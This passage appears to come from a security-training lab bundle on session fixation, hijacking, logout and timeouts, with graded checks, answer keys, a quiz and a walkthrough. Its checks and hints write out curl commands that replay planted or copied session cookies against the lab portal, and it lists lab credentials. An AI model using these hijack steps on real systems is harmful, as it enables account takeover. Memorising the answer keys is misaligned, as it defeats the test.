<li>What a session is, and where its data lies</li>
<li>What makes a session id good or bad</li>
<li>How to see in a log that somebody guesses ids</li>
<li>How to end one session, or all of them</li>
</ul>
<h2 id="s-what-a-session-is">What a session is</h2>
<p>You sign in once, and then you click around for an hour. The server must connect all these requests. It does it with a <strong>session</strong>: a small file or database line on the server, with everything that the server wants to remember about you.</p>
<ol>
<li>You send your name and your password.</li>
<li>The server checks them. It makes a new session, with a new number: the <strong>session id</strong>.</li>
<li>It sends only this number: <code>Set-Cookie: bridge_sid=...</code></li>
<li>With every request, your browser shows the number. The server looks up the session, and knows who you are.</li>
</ol>
<p>Think of a cloakroom. You get a ticket with a number, and your coat stays there. The ticket says nothing about the coat. But whoever has the ticket gets the coat.</p>
<div class="md-t"><table>
<thead>
<tr>
<th></th>
<th>In the cookie</th>
<th>On the server</th>
</tr>
</thead>
<tbody><tr>
<td>Holds</td>
<td>The id</td>
<td>User, role, start, last visit, cart</td>
</tr>
<tr>
<td>Who can change it</td>
<td>The visitor</td>
<td>Only the server</td>
</tr>
<tr>
<td>Who can end it</td>
<td>Both</td>
<td>The server, at any time</td>
</tr>
</tbody></table></div>
<p>A session on the portal looks like this:</p>
<pre><code>$ sudo cat /var/lib/bridge/sessions/1036
{
  &quot;user&quot;: &quot;martin&quot;,
  &quot;role&quot;: &quot;staff&quot;,
  &quot;started&quot;: &quot;2026-11-18T08:22:06Z&quot;,
  &quot;seen&quot;: &quot;2026-11-18T09:08:06Z&quot;,
  &quot;ip&quot;: &quot;10.20.4.66&quot;,
  &quot;agent&quot;: &quot;Mozilla/5.0 (Windows NT 10.0; Win64; x64) Tidebrowser/9.2&quot;,
  &quot;csrf&quot;: &quot;6b2f...&quot;
}
</code></pre>
<p>PHP does it nearly like this: one file per session, often in <code>/var/lib/php/sessions</code>. Other places are the memory of the program, a database, or a fast store such as <strong>Redis</strong>.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Place</th>
<th>Good</th>
<th>Bad</th>
</tr>
</thead>
<tbody><tr>
<td>Memory of the program</td>
<td>Very fast</td>
<td>Gone after a restart, and a second server does not know it</td>
</tr>
<tr>
<td>Files</td>
<td>Simple</td>
<td>Only for one server</td>
</tr>
<tr>
<td>Database or Redis</td>
<td>Shared by all servers</td>
<td>One more service to look after</td>
</tr>
</tbody></table></div>
<h2 id="s-what-makes-a-good-session-id">What makes a good session id</h2>
<p>The id replaces your password for an hour. So nobody may be able to guess it.</p>
<ul>
<li><strong>Random.</strong> It must come from a generator that is made for secrets (a CSPRNG), for example <code>/dev/urandom</code>, <code>secrets.token_hex(16)</code> in Python, or <code>crypto.randomBytes(16)</code> in Node.js. A normal random function is made for games. Its next number can be calculated. (Python and Node.js cannot be started in this lab. <code>openssl rand -hex 16</code> works.)</li>
<li><strong>Long.</strong> OWASP asks for at least <strong>64 bits</strong> of real chance. 16 random bytes are 128 bits. In hex, each sign holds 4 bits, so this is a text of 32 signs.</li>
<li><strong>Without meaning.</strong> No user name, no time, no counter. A hash of the time only looks random.</li>
</ul>
<p>How long would guessing take? Take 1,000 people who are signed in, and an attacker with 10,000 tries per second:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Id</th>
<th>Time to the first hit, on average</th>
</tr>
</thead>
<tbody><tr>
<td>A counter</td>
<td>Less than a second</td>
</tr>
<tr>
<td>32 random bits</td>
<td>About 7 minutes</td>
</tr>
<tr>
<td>64 random bits</td>
<td>About 58,000 years</td>
</tr>
<tr>
<td>128 random bits</td>
<td>Forget it</td>
</tr>
</tbody></table></div>
<p>The best advice: do not invent an own scheme. Use the sessions of your framework.</p>
<h2 id="s-when-somebody-guesses">When somebody guesses</h2>
<p>A person has one valid id. Somebody who guesses sends many wrong ones. A good portal writes this down:</p>
<pre><code>2026-11-18 02:11:03 WARN event=unknown-session ip=203.0.113.50 session=8d0b... agent=python-requests/2.32.3
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Look for</th>
<th>Because</th>
</tr>
</thead>
<tbody><tr>
<td>Many <code>unknown-session</code> from one address</td>
<td>Somebody tries numbers</td>
</tr>
<tr>
<td><code>new-address</code>: a session continues from another address</td>
<td>Perhaps a phone on the way home, perhaps a thief</td>
</tr>
<tr>
<td>A program such as <code>python-requests</code> in the staff portal</td>
<td>People use browsers</td>
</tr>
</tbody></table></div>
<p>You see that the log does not hold the id itself, but only a <strong>hash</strong> of it. The id would be a key for everybody who can read the log. The hash is enough to see which lines belong together.</p>
<p>Useful commands:</p>
<pre><code>grep unknown-session /var/log/bridge/app.log | grep -o &#39; ip=[0-9.]*&#39; | sort | uniq -c
grep -c &#39;unknown-session ip=203.0.113.50 &#39; /var/log/bridge/app.log
</code></pre>
<h2 id="s-ending-sessions">Ending sessions</h2>
<p>If you delete the session on the server, it is over at once. The cookie in the browser stays, but it is a ticket for an empty hook.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Whom</th>
<th>How, on this server</th>
</tr>
</thead>
<tbody><tr>
<td>Everybody</td>
<td><code>sudo rm /var/lib/bridge/sessions/*</code></td>
</tr>
<tr>
<td>One person</td>
<td><code>sudo grep -l &#39;&quot;user&quot;: &quot;mary&quot;&#39; /var/lib/bridge/sessions/*</code> shows the files, then <code>sudo rm</code></td>
</tr>
</tbody></table></div>
<p>Do it when somebody leaves the company, when a laptop is lost, when a password was stolen, and after you changed how the ids are made. This is a big advantage of sessions on the server. You will see in the lab &quot;Access and refresh tokens&quot; that it is much harder with tokens.</p>
<p>Everybody has to sign in again afterwards. So tell people before you do it.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html" target="_blank" rel="noopener noreferrer">Session Management Cheat Sheet, OWASP</a></li>
<li><a href="https://pages.nist.gov/800-63-4/sp800-63b.html" target="_blank" rel="noopener noreferrer">NIST SP 800-63B, session management</a></li>
<li><a href="https://docs.python.org/3/library/secrets.html" target="_blank" rel="noopener noreferrer">secrets, random numbers for secrets in Python</a></li>
</ul>
`,module:"15-cookies"},{schema_version:1,id:"06-login-and-logout",title:"Sign in, sign out, stolen",summary:"A session has a birth, a life and an end, and the portal makes a mistake at each of them. Plant a session id on Mary, use a session after the sign-out, and let one live for days. Then repair all three.",track:"core",difficulty:"intermediate",estimated_minutes:55,tags:["sessions","session fixation","session hijacking","logout","timeout","login"],objectives:["Explain session theft and session fixation","Renew the id at the sign-in, and delete the session at the sign-out","Set an idle limit and an absolute limit","Find and end a foreign session"],standards:{cwe:["CWE-384","CWE-613","CWE-598"],owasp:["A07:2025"],nist:["SP 800-63B"],mitre_attack:["T1539","T1550.004"]},lesson:"lesson.md",desktop:{machine:"linux",world:{admin:!0,host:"bridge01",ip:"10.20.4.60"},kits:["web","cookies"],apps:["tide","terminal","editor","files","guide"],open:["tide","terminal"],banner:!1,notify:{title:"From Mary: is somebody in my account?",body:"Yesterday my profile was open on a computer that I had never seen. I had clicked a link to our portal in an email, and signed in as always. And I did sign out in the evening, I am sure! Please test with my account: mary, Lantern-Quay-7. You are on bridge01, the sudo password is shellschool.",icon:"tide"},web:{sites:[{use:"bridge",anon:!0,settings:{SESSION_ID_FROM_URL:!0,SESSION_ACCEPT_UNKNOWN_ID:!0,SESSION_NEW_ID_AT_LOGIN:!1,SESSION_DELETE_AT_LOGOUT:!1,SESSION_IDLE_SECONDS:null,SESSION_MAX_SECONDS:null,CSRF_TOKENS:!1},show:["SESSION_ID_FROM_URL","SESSION_ACCEPT_UNKNOWN_ID","SESSION_NEW_ID_AT_LOGIN","SESSION_DELETE_AT_LOGOUT","SESSION_IDLE_SECONDS","SESSION_MAX_SECONDS"],sessions:[{id:"5be1c07f3a9d4e62b8f0a1d2c3e4f567",user:"mary",ago:41,seen:12,ip:"198.51.100.23",agent:"curl"},{id:"90aa1c2f77de4b0c8a5b6c7d8e9f0a1b",user:"lily",ago:75,seen:4,ip:"10.20.4.58"}]}],start:"https://bridge.harbourline.lab/login"}},checks:[{id:"devices",title:"Sign in as mary in Tidebrowser, and open the page `Devices`. One of the sessions is not from this company. What is its address?",type:"answer_submitted",prompt:"IP address",accept:["198.51.100.23"],see:{t:"The life of a session",id:"s-the-life-of-a-session"},near:[{k:"ans",v:"10.20.4.60",html:"This is you, on the server bridge01. Look for an address that does not begin with 10."},{k:"ans",v:"10.20.4.58",html:"That is Lily, and she should not even be on this page. Look at the first line again."}],hints:["Sign in at <code>https://bridge.harbourline.lab/login</code>: <code>mary</code>, <code>Lantern-Quay-7</code>. Then click <code>Devices</code>.","Addresses of this company begin with <code>10.20.4.</code>","The other one is <strong>198.51.100.23</strong>, and its program is curl, not a browser."],learnHtml:"Mary is right to ask. The portal has a page that shows every open session of a person, with the address and the program. Two of them are hers at most. Look for the one that does not fit.",answer:{v:"198.51.100.23"},titleHtml:"Sign in as mary in Tidebrowser, and open the page <code>Devices</code>. One of the sessions is not from this company. What is its address?"},{id:"kick",title:"Throw the stranger out, with the button on the same page",type:"simulated_state",condition:"rawLike(/^POST \\/devices\\/end [\\s\\S]*=>\\nHTTP\\/\\S+ 303/)",see:{t:"The life of a session",id:"s-the-life-of-a-session"},near:[{k:"if",cond:"tide.url ~ /\\/devices/",html:"You are on the right page. Press the button <code>Sign out</code> at the end of the line of the stranger."}],hints:["The page <code>Devices</code> has a button at the end of the line.","Press <code>Sign out</code> in the line with the address 198.51.100.23."],learnHtml:"A session on the server can be ended at any time. This is what the button does: it deletes the session of the other device. The cookie of the stranger is still there, but it opens nothing any more.",answer:{steps:["Press <code>Sign out</code> in the line with the address 198.51.100.23."]},titleHtml:"Throw the stranger out, with the button on the same page"},{id:"plant",title:"How did he get in? Play it through. The stranger sends a link by email, and Mary clicks it: open `https://bridge.harbourline.lab/login?sid=planted-by-a-stranger`. Look at the cookie",type:"simulated_state",condition:"cook(bridge_sid, value == planted-by-a-stranger)",see:{t:"Fixation: you have his id",id:"s-fixation-you-have-his-id"},near:[{k:"if",cond:"tide.url ~ /[?]sid=/",html:"The portal took the id. If the value is another one, write <code>planted-by-a-stranger</code> exactly like this."}],hints:["Copy the whole address from the task into the address bar.","<code>DevTools</code>, <code>Storage</code>, <code>Cookies</code>: look at the value of <code>bridge_sid</code>.","It is <code>planted-by-a-stranger</code>. Mary does not see anything strange. She sees the normal sign-in page."],learnHtml:"Now you find out how it began. The link in the email was a real link to the real portal. Only the end was special. The portal takes the session id out of the address, and writes it into the cookie.",answer:{steps:["It is <code>planted-by-a-stranger</code>.","Mary does not see anything strange.","She sees the normal sign-in page."]},titleHtml:"How did he get in? Play it through. The stranger sends a link by email, and Mary clicks it: open <code>https://bridge.harbourline.lab/login?sid=planted-by-a-stranger</code>. Look at the cookie"},{id:"take",title:"Mary signs in as always: do it. Then be the stranger in the terminal: ask for `/me` with the session `planted-by-a-stranger`",type:"simulated_state",condition:"handLike(/^GET \\/me [\\s\\S]*bridge_sid=planted-by-a-stranger[\\s\\S]*=>\\n[\\s\\S]*Mary Oakley/i)",see:{t:"Fixation: you have his id",id:"s-fixation-you-have-his-id"},near:[{k:"if",cond:"handLike(/^GET \\/me [\\s\\S]*planted[\\s\\S]*401/i)",html:"The session exists, but nobody has signed in with it yet. Let Mary sign in first, in Tidebrowser."},{k:"if",cond:"rawLike(/^POST \\/login [\\s\\S]*planted[\\s\\S]*=>\\nHTTP\\/\\S+ 303/i)",html:"Mary is in. Now ask for <code>/me</code> in the terminal, with the planted session."}],hints:["First sign in as mary in the same tab, with the planted cookie.","Then in the terminal: <code>curl -b &#39;bridge_sid=planted-by-a-stranger&#39;</code>, and the address with <code>/me</code>.","<code>curl -b &#39;bridge_sid=planted-by-a-stranger&#39; https://bridge.harbourline.lab/me</code>"],learnHtml:"Mary types her correct password into the correct page. The portal connects her name with the session that is already there. And the stranger knows its id, because he thought of it himself.",answer:{steps:["<code>curl -b &#39;bridge_sid=planted-by-a-stranger&#39; https://bridge.harbourline.lab/me</code>"]},titleHtml:"Mary signs in as always: do it. Then be the stranger in the terminal: ask for <code>/me</code> with the session <code>planted-by-a-stranger</code>"},{id:"renew",title:"The most important repair: the portal makes a **new** session id at the sign-in",type:"simulated_state",condition:"setting(bridge, SESSION_NEW_ID_AT_LOGIN == True)",see:{t:"Fixation: you have his id",id:"s-fixation-you-have-his-id"},near:[{k:"if",cond:"has(/srv/bridge/settings.py, /^SESSION_NEW_ID_AT_LOGIN\\s*=\\s*True/m)",html:"The file is right. Restart the service, so that it reads the file."},{k:"if",cond:"has(/srv/bridge/settings.py, /^SESSION_NEW_ID_AT_LOGIN\\s*=\\s*true/m)",html:"Python writes it with a big letter: <code>True</code>."}],hints:["<code>sudo nano /srv/bridge/settings.py</code>. The line is <code>SESSION_NEW_ID_AT_LOGIN</code>.","Write <code>True</code>, save, then <code>sudo systemctl restart bridge</code>.","<code>sudo sed -i &#39;s/^SESSION_NEW_ID_AT_LOGIN.*/SESSION_NEW_ID_AT_LOGIN = True/&#39; /srv/bridge/settings.py</code>, then the restart."],learnHtml:"One rule makes the whole trick useless. At the moment of the sign-in, the portal throws the old session away and makes a new id. Only the browser of Mary gets it.",answer:{cmds:["sudo sed -i 's/^SESSION_NEW_ID_AT_LOGIN.*/SESSION_NEW_ID_AT_LOGIN = True/' /srv/bridge/settings.py","sudo systemctl restart bridge"]},titleHtml:"The most important repair: the portal makes a <strong>new</strong> session id at the sign-in"},{id:"proof",title:"Play it again: open the planted link, sign in as Mary, and try the planted session in the terminal. Now the stranger stays outside",type:"simulated_state",condition:"sinceRawLike(renew, /^POST \\/login [\\s\\S]*bridge_sid=planted-by-a-stranger[\\s\\S]*=>\\nHTTP\\/\\S+ 303/i) && sinceRawLike(renew, /^GET \\/me [\\s\\S]*bridge_sid=planted-by-a-stranger[\\s\\S]*=>\\nHTTP\\/\\S+ 401/i)",see:{t:"Fixation: you have his id",id:"s-fixation-you-have-his-id"},near:[{k:"if",cond:"sinceRawLike(renew, /^POST \\/login [\\s\\S]*planted[\\s\\S]*=>\\nHTTP\\/\\S+ 303/i)",html:"Mary is in, with a new id. Now the stranger tries the planted one in the terminal."},{k:"if",cond:"setting(bridge, SESSION_NEW_ID_AT_LOGIN == True)",html:"First open the planted link in Tidebrowser and sign in, then use curl."}],hints:["Open <code>https://bridge.harbourline.lab/login?sid=planted-by-a-stranger</code> again, and sign in as mary.","Then <code>curl -b &#39;bridge_sid=planted-by-a-stranger&#39; https://bridge.harbourline.lab/me</code>","The answer is: not signed in."],learnHtml:"Test the repair with the attack itself. The link still plants the id, that has not changed. But look at the cookie after the sign-in: it has a new value.",answer:{steps:["The answer is: not signed in."]},titleHtml:"Play it again: open the planted link, sign in as Mary, and try the planted session in the terminal. Now the stranger stays outside"},{id:"doors",title:"Close the two doors that made it so easy: no session id from the address, and no id that the portal did not make itself",type:"simulated_state",condition:"setting(bridge, SESSION_ID_FROM_URL == False) && setting(bridge, SESSION_ACCEPT_UNKNOWN_ID == False)",see:{t:"Fixation: you have his id",id:"s-fixation-you-have-his-id"},near:[{k:"if",cond:"setting(bridge, SESSION_ID_FROM_URL == False)",html:"One door is closed. The other one is <code>SESSION_ACCEPT_UNKNOWN_ID</code>."},{k:"if",cond:"setting(bridge, SESSION_ACCEPT_UNKNOWN_ID == False)",html:"One door is closed. The other one is <code>SESSION_ID_FROM_URL</code>."}],hints:["Two lines in the same file, and one restart.","<code>SESSION_ID_FROM_URL = False</code> and <code>SESSION_ACCEPT_UNKNOWN_ID = False</code>","<code>sudo sed -i &#39;s/^\\(SESSION_ID_FROM_URL\\|SESSION_ACCEPT_UNKNOWN_ID\\) = .*/\\1 = False/&#39; /srv/bridge/settings.py</code>, then the restart. Or change the lines with nano."],learnHtml:"The lock is good now. But why leave the doors open? Nobody needs a session id in the address. And an id that the portal did not make itself can only come from a mistake or from an attack.",answer:{cmds:["sudo sed -i 's/^SESSION_ID_FROM_URL.*/SESSION_ID_FROM_URL = False/; s/^SESSION_ACCEPT_UNKNOWN_ID.*/SESSION_ACCEPT_UNKNOWN_ID = False/' /srv/bridge/settings.py","sudo systemctl restart bridge"]},titleHtml:"Close the two doors that made it so easy: no session id from the address, and no id that the portal did not make itself"},{id:"logout",title:"Now the sign-out. Sign in with curl and keep the cookie in `jar.txt`. Make a copy of the file, sign out, and ask for `/me` with the **copy**. You are still inside",detail:"Signing out is a POST to `/logout`",type:"simulated_state",condition:"ghost(200)",see:{t:"The sign-out",id:"s-the-sign-out"},near:[{k:"if",cond:"sentLike(/^curl GET https:\\/\\/bridge\\S+\\/logout 405/)",html:"Signing out is a POST. Add <code>-d &#39;&#39;</code>."},{k:"if",cond:"sentLike(/^curl POST https:\\/\\/bridge\\S+\\/logout 303/)",html:"You are signed out. Now ask for <code>/me</code> with the copy that you made before: <code>-b copy.txt</code>."},{k:"prog",name:"curl"}],hints:["Sign in: <code>curl -c jar.txt -d &#39;user=mary&amp;password=Lantern-Quay-7&#39; https://bridge.harbourline.lab/login</code>. Then <code>cp jar.txt copy.txt</code>.","Sign out: <code>curl -b jar.txt -c jar.txt -d &#39;&#39; https://bridge.harbourline.lab/logout</code>","The thief: <code>curl -b copy.txt https://bridge.harbourline.lab/me</code>. The name of Mary appears."],learnHtml:"Mary signed out, she is sure. The portal said so, too. Test what that means. A copy of the cookie jar plays the thief, who took the cookie before the sign-out.",answer:{cmds:["curl -s -c jar.txt -d 'user=mary&password=Lantern-Quay-7' https://bridge.harbourline.lab/login","cp jar.txt copy.txt","curl -s -b jar.txt -c jar.txt -d '' https://bridge.harbourline.lab/logout","curl -s -b copy.txt https://bridge.harbourline.lab/me"]},titleHtml:"Now the sign-out. Sign in with curl and keep the cookie in <code>jar.txt</code>. Make a copy of the file, sign out, and ask for <code>/me</code> with the <strong>copy</strong>. You are still inside",detailHtml:"Signing out is a POST to <code>/logout</code>"},{id:"out",title:"Let the portal delete the session itself at the sign-out. Repeat your test: the copy must be worthless",type:"simulated_state",condition:"setting(bridge, SESSION_DELETE_AT_LOGOUT == True) && ghost(401)",see:{t:"The sign-out",id:"s-the-sign-out"},near:[{k:"if",cond:"setting(bridge, SESSION_DELETE_AT_LOGOUT == True)",html:"The setting is active. Repeat the test from the beginning: sign in, copy, sign out, ask with the copy."},{k:"if",cond:"has(/srv/bridge/settings.py, /^SESSION_DELETE_AT_LOGOUT\\s*=\\s*True/m)",html:"The file is right. Restart the service."}],hints:["The setting is <code>SESSION_DELETE_AT_LOGOUT</code>. Then restart.","Repeat the four commands: sign in, copy, sign out, <code>/me</code> with the copy.","This time the answer is 401, <code>unknown-session</code>."],learnHtml:"Two things must happen at a sign-out: the browser throws the cookie away, and the server throws the session away. The second one is the important one, and it is missing.",answer:{cmds:["sudo sed -i 's/^SESSION_DELETE_AT_LOGOUT.*/SESSION_DELETE_AT_LOGOUT = True/' /srv/bridge/settings.py","sudo systemctl restart bridge","curl -s -c jar.txt -d 'user=mary&password=Lantern-Quay-7' https://bridge.harbourline.lab/login","cp jar.txt copy.txt","curl -s -b jar.txt -c jar.txt -d '' https://bridge.harbourline.lab/logout","curl -s -b copy.txt https://bridge.harbourline.lab/me"]},titleHtml:"Let the portal delete the session itself at the sign-out. Repeat your test: the copy must be worthless"},{id:"forever",title:"Sign in with curl again, and ask for `/me`. Then go on a trip: `labclock +3d`. Ask once more. The session has waited for you",type:"simulated_state",condition:"stays(172800)",see:{t:"Two limits",id:"s-two-limits"},near:[{k:"if",cond:"labclock >= 172800",html:"The clock has moved. Ask with the cookie that you got <strong>before</strong> the trip."},{k:"cmd",re:"^sleep",fl:"",html:"That would take long. Use <code>labclock +3d</code>."}],hints:["Sign in with <code>-c jar.txt</code>, and ask for <code>/me</code> with <code>-b jar.txt</code>.","Then <code>labclock +3d</code>. This moves the clock of the lab by three days.","Ask for <code>/me</code> again, with the same file."],learnHtml:"And if somebody never signs out? Most people only close the window. Then the session lies on the server and waits. See for how long.",answer:{cmds:["curl -s -c jar.txt -d 'user=mary&password=Lantern-Quay-7' https://bridge.harbourline.lab/login","curl -s -b jar.txt https://bridge.harbourline.lab/me","labclock +3d","curl -s -b jar.txt https://bridge.harbourline.lab/me"]},titleHtml:"Sign in with curl again, and ask for <code>/me</code>. Then go on a trip: <code>labclock +3d</code>. Ask once more. The session has waited for you"},{id:"limits",title:"Set both limits: 15 minutes without a click, and 8 hours in total",detail:"`SESSION_IDLE_SECONDS` and `SESSION_MAX_SECONDS`",type:"simulated_state",condition:"setting(bridge, SESSION_IDLE_SECONDS == 900) && setting(bridge, SESSION_MAX_SECONDS == 28800)",see:{t:"Two limits",id:"s-two-limits"},near:[{k:"if",cond:"setting(bridge, SESSION_IDLE_SECONDS == 15)",html:"These are seconds. 15 minutes are 900."},{k:"if",cond:"setting(bridge, SESSION_IDLE_SECONDS == 900)",html:"The first limit is right. 8 hours are 28800 seconds."},{k:"if",cond:"has(/srv/bridge/settings.py, /^SESSION_IDLE_SECONDS\\s*=\\s*(900|15 \\* 60)/m)",html:"The file looks good. Restart the service."}],hints:["15 minutes are <code>15 * 60</code>, and 8 hours are <code>8 * 60 * 60</code>.","<code>SESSION_IDLE_SECONDS = 900</code> and <code>SESSION_MAX_SECONDS = 28800</code>, then restart.","<code>sudo sed -i &#39;s/^SESSION_IDLE_SECONDS.*/SESSION_IDLE_SECONDS = 15 * 60/; s/^SESSION_MAX_SECONDS.*/SESSION_MAX_SECONDS = 8 * 60 * 60/&#39; /srv/bridge/settings.py</code>"],learnHtml:"A session needs an end that does not depend on the user. Two numbers, both in seconds. You may write a small calculation, Python understands it.",answer:{cmds:["sudo sed -i 's/^SESSION_IDLE_SECONDS.*/SESSION_IDLE_SECONDS = 15 * 60/; s/^SESSION_MAX_SECONDS.*/SESSION_MAX_SECONDS = 8 * 60 * 60/' /srv/bridge/settings.py","sudo systemctl restart bridge"]},titleHtml:"Set both limits: 15 minutes without a click, and 8 hours in total",detailHtml:"<code>SESSION_IDLE_SECONDS</code> and <code>SESSION_MAX_SECONDS</code>"},{id:"idle",title:"Sign in, wait 20 minutes with `labclock +20m`, and ask for `/me`. What does the portal give as the `reason`?",type:"answer_submitted",prompt:"One word",accept:["idle"],see:{t:"Two limits",id:"s-two-limits"},near:[{k:"ans",v:"too-old",html:"That is the other limit. Sign in again, and wait only 20 minutes."},{k:"ans",v:"unknown-session",html:"This session was ended before. Sign in again with <code>-c jar.txt</code>."}],hints:["Sign in with <code>-c jar.txt</code>, then <code>labclock +20m</code>.","<code>curl -b jar.txt https://bridge.harbourline.lab/me</code>, and read the field <code>reason</code>.","The reason is <strong>idle</strong>."],learnHtml:"Mary goes to lunch, and her browser stays open. After 15 minutes without a request, the portal does not know her any more. The answer even says why.",answer:{v:"idle"},titleHtml:"Sign in, wait 20 minutes with <code>labclock +20m</code>, and ask for <code>/me</code>. What does the portal give as the <code>reason</code>?"},{id:"max",title:"A thief clicks every ten minutes, so that the first limit never helps. Do it like him, until the second limit ends it",detail:"A loop with `labclock +10m` and `curl`",type:"simulated_state",condition:'rawLike(/"reason": "too-old"/)',see:{t:"Two limits",id:"s-two-limits"},near:[{k:"if",cond:'rawLike(/"reason"',html:"&quot;idle&quot;/): It ended because of the idle limit. Your steps must be shorter than 15 minutes, and you must sign in right before."},{k:"if",cond:'rawLike(/"reason"',html:"&quot;unknown-session&quot;/): The session was over already. Sign in again directly before the loop."}],hints:["Sign in first. Then a loop: <code>labclock +10m</code>, and <code>curl</code> for <code>/me</code>, fifty times.","<code>for i in $(seq 50); do labclock +10m; curl -s -b jar.txt https://bridge.harbourline.lab/me; done</code>","After 8 hours the reason changes from nothing to <code>too-old</code>."],learnHtml:"A thief does not go to lunch. A small script sends a request every ten minutes, and the idle limit never strikes. Only the second limit stops him. Write the script, it is one line.",answer:{cmds:["curl -s -c jar.txt -d 'user=mary&password=Lantern-Quay-7' https://bridge.harbourline.lab/login","for i in $(seq 50); do labclock +10m; curl -s -b jar.txt https://bridge.harbourline.lab/me | grep reason; done"]},titleHtml:"A thief clicks every ten minutes, so that the first limit never helps. Do it like him, until the second limit ends it",detailHtml:"A loop with <code>labclock +10m</code> and <code>curl</code>"}],flags:[],quiz:[{id:"q1",prompt:"What is session **fixation**?",options:["The victim signs in with an id of the attacker","The session never ends","The attacker guesses the id of a person who is signed in","The server gives two people the same id by accident"],correct:0,explanation:"In a theft, the attacker gets your id after the sign-in. In a fixation he gives you his id before it. A new id at the sign-in makes the old one worthless.",promptHtml:"What is session <strong>fixation</strong>?",optionsHtml:["The victim signs in with an id of the attacker","The session never ends","The attacker guesses the id of a person who is signed in","The server gives two people the same id by accident"],explHtml:"In a theft, the attacker gets your id after the sign-in. In a fixation he gives you his id before it. A new id at the sign-in makes the old one worthless."},{id:"q2",prompt:"A portal answers the sign-out only with a cookie that has `Max-Age=0`. What is missing?",options:["The password must be changed","The browser must be closed","The session on the server must be deleted","The cookie needs a new name"],correct:2,explanation:"This line clears one browser. Whoever has a copy of the id goes on using it. Only the server can really end a session.",promptHtml:"A portal answers the sign-out only with a cookie that has <code>Max-Age=0</code>. What is missing?",optionsHtml:["The password must be changed","The browser must be closed","The session on the server must be deleted","The cookie needs a new name"],explHtml:"This line clears one browser. Whoever has a copy of the id goes on using it. Only the server can really end a session."},{id:"q3",prompt:"The idle limit is 15 minutes. Why does the portal need an absolute limit as well?",options:["Because the cookie in the browser would become too old","Because clocks are never exact","A thief can keep the session awake","For people who type slowly"],correct:2,explanation:"The idle limit helps when a computer is left alone. Against somebody who uses the stolen session all the time, only a fixed end helps.",promptHtml:"The idle limit is 15 minutes. Why does the portal need an absolute limit as well?",optionsHtml:["Because the cookie in the browser would become too old","Because clocks are never exact","A thief can keep the session awake","For people who type slowly"],explHtml:"The idle limit helps when a computer is left alone. Against somebody who uses the stolen session all the time, only a fixed end helps."},{id:"q4",prompt:"When should a portal change the session id?",options:["Only if the user has asked for a new one","After each click","Once a year","At the sign-in, and with new rights"],correct:3,explanation:"Whenever the session becomes more valuable, an old copy of the id must not become more valuable with it. Changing the password belongs to this list, too.",promptHtml:"When should a portal change the session id?",optionsHtml:["Only if the user has asked for a new one","After each click","Once a year","At the sign-in, and with new rights"],explHtml:"Whenever the session becomes more valuable, an old copy of the id must not become more valuable with it. Changing the password belongs to this list, too."},{id:"q5",prompt:"Why is a session id in the address (`?sid=...`) a bad idea?",options:["The server cannot read the end of the address","It makes the page slower","Addresses end up in logs and chats","Addresses may contain only letters"],correct:2,explanation:"Somebody copies the address into a chat, and gives away his session with it. It also makes planting an id very easy.",promptHtml:"Why is a session id in the address (<code>?sid=...</code>) a bad idea?",optionsHtml:["The server cannot read the end of the address","It makes the page slower","Addresses end up in logs and chats","Addresses may contain only letters"],explHtml:"Somebody copies the address into a chat, and gives away his session with it. It also makes planting an id very easy."}],groups:[{title:"A stranger in the account",checks:["devices","kick"]},{title:"Planted",checks:["plant","take","renew","proof","doors"]},{title:"Signed out?",checks:["logout","out"]},{title:"Too old",checks:["forever","limits","idle","max"]}],walk:`<ol>
<li>Sign in at <code>https://bridge.harbourline.lab/login</code>, and choose <code>Devices</code>.</li>
<li>Press <code>Sign out</code> in the line of the stranger.</li>
<li>Open the planted link, then <code>DevTools</code>, <code>Storage</code>.</li>
<li>Sign in as mary there. Then <code>curl -b &#39;bridge_sid=planted-by-a-stranger&#39; https://bridge.harbourline.lab/me</code></li>
<li><code>SESSION_NEW_ID_AT_LOGIN = True</code>, then <code>sudo systemctl restart bridge</code>.</li>
<li>Steps 3 and 4 again.</li>
<li><code>SESSION_ID_FROM_URL = False</code> and <code>SESSION_ACCEPT_UNKNOWN_ID = False</code>, restart.</li>
<li>The four commands from &quot;The sign-out&quot;.</li>
<li><code>SESSION_DELETE_AT_LOGOUT = True</code>, restart, the four commands again.</li>
<li>Sign in with <code>-c jar.txt</code>, <code>curl -b jar.txt .../me</code>, <code>labclock +3d</code>, and <code>/me</code> again.</li>
<li><code>SESSION_IDLE_SECONDS = 900</code> and <code>SESSION_MAX_SECONDS = 28800</code>, restart.</li>
<li>Sign in, <code>labclock +20m</code>, <code>/me</code>.</li>
<li>Sign in, then <code>for i in $(seq 50); do labclock +10m; curl -s -b jar.txt https://bridge.harbourline.lab/me; done</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How a session is stolen, and how one is planted</li>
<li>What must happen at the sign-in and at the sign-out</li>
<li>Which time limits a session needs, and why there are two</li>
<li>How a user finds and ends a foreign session</li>
</ul>
<h2 id="s-the-life-of-a-session">The life of a session</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Moment</th>
<th>What a good portal does</th>
</tr>
</thead>
<tbody><tr>
<td>Before the sign-in</td>
<td>Perhaps a session without a name, for a cart or a form</td>
</tr>
<tr>
<td><strong>Sign-in</strong></td>
<td>A <strong>new</strong> id. The old one is deleted</td>
</tr>
<tr>
<td>During the visit</td>
<td>Writes down the last visit, and looks at the limits</td>
</tr>
<tr>
<td>More rights, or a new password</td>
<td>A new id again. The other sessions end</td>
</tr>
<tr>
<td><strong>Sign-out</strong></td>
<td>Deletes the session on the server, and the cookie</td>
</tr>
<tr>
<td>Nobody comes back</td>
<td>The limits end it</td>
</tr>
</tbody></table></div>
<p>The page <code>Devices</code> of Bridge shows all your open sessions. Many large services have such a page. It is a good place to look at once a month.</p>
<h2 id="s-theft-somebody-has-your-id">Theft: somebody has your id</h2>
<p>Taking over a session is called <strong>session hijacking</strong>. The thief does not need your password, and also not the second factor that you typed at the sign-in. Both were asked before. The ways to the id:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Way</th>
<th>What stops it</th>
</tr>
</thead>
<tbody><tr>
<td>Listening on the network</td>
<td>https and <code>Secure</code></td>
</tr>
<tr>
<td>A foreign script in the page</td>
